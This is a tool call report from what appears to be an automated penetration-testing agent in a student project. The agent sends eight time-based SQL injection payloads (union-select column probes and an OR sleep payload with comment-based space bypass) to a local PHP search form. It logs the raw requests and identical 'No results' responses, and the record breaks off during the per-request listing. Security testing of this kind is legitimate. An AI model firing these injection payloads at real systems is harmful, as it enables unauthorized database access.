# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MsHfTbld7yUG91RofJ2swdkjj3
- **Identifier**: sleep_cols_matrix

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 1
delay-seconds: 0
form:
    username: '{{params(p)}}'
fuzztag: true
https: auto
max-body-size: 4096
max-requests: 8
method: POST
query: {}
redirect-times: 3
runtime_id: bc64f571-ca6c-47a2-9742-963918c6c74e
timeout: 10
url: http://127.0.0.1:8080/search.php
variables:
    p:
        - x'/**/union/**/select/**/1,2,sleep(3)#
        - x'/**/union/**/select/**/1,2,3,4,5,6,sleep(3)#
        - x'/**/union/**/select/**/1,2,3,4,5,6,7,8,sleep(3)#
        - x'/**/union/**/select/**/1,2,3,4,5,6,7,8,9,10,sleep(3)#
        - x'/**/union/**/select/**/sleep(3)#
        - x'/**/or/**/sleep(3)#
        - x'/**/union/**/select/**/1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,sleep(3)#
        - x
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 372,
      "duration_ms": 5,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 83\r\n\r\nusername=x%27%2F%2A%2A%2Funion%2F%2A%2A%2Fselect%2F%2A%2A%2F1%2C2%2Csleep%283%29%23",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 332,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:41:00 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-718932156.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:41:00 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_received": true,
      "response_size": 570,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8080/search.php"
    },
    {
      "artifact_error": null,
      "body_size": 372,
      "duration_ms": 5,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 99\r\n\r\nusername=x%27%2F%2A%2A%2Funion%2F%2A%2A%2Fselect%2F%2A%2A%2F1%2C2%2C3%2C4%2C5%2C6%2Csleep%283%29%23",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 348,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:41:00 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3252727871.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:41:00 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_received": true,
      "response_size": 570,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8080/search.php"
    },
    {
      "artifact_error": null,
      "body_size": 372,
      "duration_ms": 6,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 107\r\n\r\nusername=x%27%2F%2A%2A%2Funion%2F%2A%2A%2Fselect%2F%2A%2A%2F1%2C2%2C3%2C4%2C5%2C6%2C7%2C8%2Csleep%283%29%23",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 357,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:41:00 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1853673170.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:41:00 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_received": true,
      "response_size": 570,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8080/search.php"
    },
    {
      "artifact_error": null,
      "body_size": 372,
      "duration_ms": 8,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 116\r\n\r\nusername=x%27%2F%2A%2A%2Funion%2F%2A%2A%2Fselect%2F%2A%2A%2F1%2C2%2C3%2C4%2C5%2C6%2C7%2C8%2C9%2C10%2Csleep%283%29%23",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 366,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:41:00 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3524798603.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:41:00 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_received": true,
      "response_size": 570,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8080/search.php"
    },
    {
      "artifact_error": null,
      "body_size": 372,
      "duration_ms": 8,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 75\r\n\r\nusername=x%27%2F%2A%2A%2Funion%2F%2A%2A%2Fselect%2F%2A%2A%2Fsleep%283%29%23",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 324,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:41:00 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-239082996.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:41:00 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_received": true,
      "response_size": 570,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8080/search.php"
    },
    {
      "artifact_error": null,
      "body_size": 372,
      "duration_ms": 8,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 54\r\n\r\nusername=x%27%2F%2A%2A%2For%2F%2A%2A%2Fsleep%283%29%23",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 303,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:41:00 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3891036226.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:41:00 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_received": true,
      "response_size": 570,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8080/search.php"
    },
    {
      "artifact_error": null,
      "body_size": 372,
      "duration_ms": 7,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 7,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 141\r\n\r\nusername=x%27%2F%2A%2A%2Funion%2F%2A%2A%2Fselect%2F%2A%2A%2F1%2C2%2C3%2C4%2C5%2C6%2C7%2C8%2C9%2C10%2C11%2C12%2C13%2C14%2C15%2Csleep%283%29%23",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 391,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:41:00 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-941549147.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:41:00 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_received": true,
      "response_size": 570,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8080/search.php"
    },
    {
      "artifact_error": null,
      "body_size": 372,
      "duration_ms": 20,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 8,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/search.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /search.php HTTP/1.1\r\nHost: 127.0.0.1:8080\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 10\r\n\r\nusername=x",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 259,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:41:00 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1750761490.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 13:41:00 GMT\r\nServer: Apache/2.4.54 (Debian)\r\nX-Powered-By: PHP/7.4.33\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 372\r\n\r\nYou are connected successfully!\u003cbr/\u003e No results\n\u003c!-- The search form --\u003e \n\u003cform action=\"search.php\" method=\"POST\"\u003e\n\u003cdiv class=\"form-group\"\u003e\n  \u003clabel for=\"user\"\u003eUsername:\u003c/label\u003e\n  \u003cinput type=\"text\" class=\"form-control\" id=\"username\" name=\"username\"\u003e\n\u003c/div\u003e\n\u003cbutton type=\"submit\" class=\"btn btn-default\"\u003eValidate\u003c/button\u003e\n\u003c/form\u003e\n\u003ca href=\"/index.php\"\u003eBack to index\u003c/a\u003e\u003cbr\u003e",
      "response_received": true,
      "response_size": 570,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8080/search.php"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-1519554797.txt",
  "request_completed_count": 8,
  "request_count": 8,
  "request_sent_count": 8,
  "response_received_count": 8,
  "status_code_distribution": {
    "200": 8
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 8 requests, concurrent=1 ===
[info] [1/8] http://127.0.0.1:8080/search.php -> status=200, body=372 bytes, duration=5ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/8] http://127.0.0.1:8080/search.php -> status=200, body=372 bytes, duration=5ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/8] http://127.0.0.1:8080/search.php -> status=200, body=372 bytes, duration=6ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/8] http://127.0.0.1:8080/search.php -> status=200, body=372 bytes, duration=8ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [5/8] http://127.0.0.1:8080/search.php -> status=200, body=372 bytes, duration=8ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [6/8] http://127.0.0.1:8080/search.php -> status=200, body=372 bytes, duration=8ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [7/8] http://127.0.0.1:8080/search.php -> status=200, body=372 bytes, duration=7ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [8/8] http://127.0.0.1:8080/search.php -> status=200, body=372 bytes, duration=20ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-1519554797.txt
[info] === Batch Request Summary ===
Total: 8, Sent: 8, Responses: 8, Filtered: 0, Transport errors: 0
Status distribution: map[200:8]

--- Request #1 ---
URL: http://127.0.0.1:8080/search.php
Path: /search.php
HTTPS: false
Status: 200
Size: 372 bytes
Duration: 5ms
request #1 packet (preview):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 83

username=x%27%2F%2A%2A%2Funion%2F%2A%2A%2Fselect%2F%2A%2A%2F1%2C2%2Csleep%283%29%23
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-718932156.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 13:41:00 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

--- Request #2 ---
URL: http://127.0.0.1:8080/search.php
Path: /search.php
HTTPS: false
Status: 200
Size: 372 bytes
Duration: 5ms
request #2 packet (preview):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 99

username=x%27%2F%2A%2A%2Funion%2F%2A%2A%2Fselect%2F%2A%2A%2F1%2C2%2C3%2C4%2C5%2C6%2Csleep%283%29%23
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3252727871.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 13:41:00 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

--- Request #3 ---
URL: http://127.0.0.1:8080/search.php
Path: /search.php
HTTPS: false
Status: 200
Size: 372 bytes
Duration: 6ms
request #3 packet (preview):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 107

username=x%27%2F%2A%2A%2Funion%2F%2A%2A%2Fselect%2F%2A%2A%2F1%2C2%2C3%2C4%2C5%2C6%2C7%2C8%2Csleep%283%29%23
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1853673170.txt
Response:
HTTP/1.1 200 OK
Date: Tue, 01 Dec 2026 13:41:00 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>

--- Request #4 ---
URL: http://127.0.0.1:8080/search.php
Path: /search.php
HTTPS: false
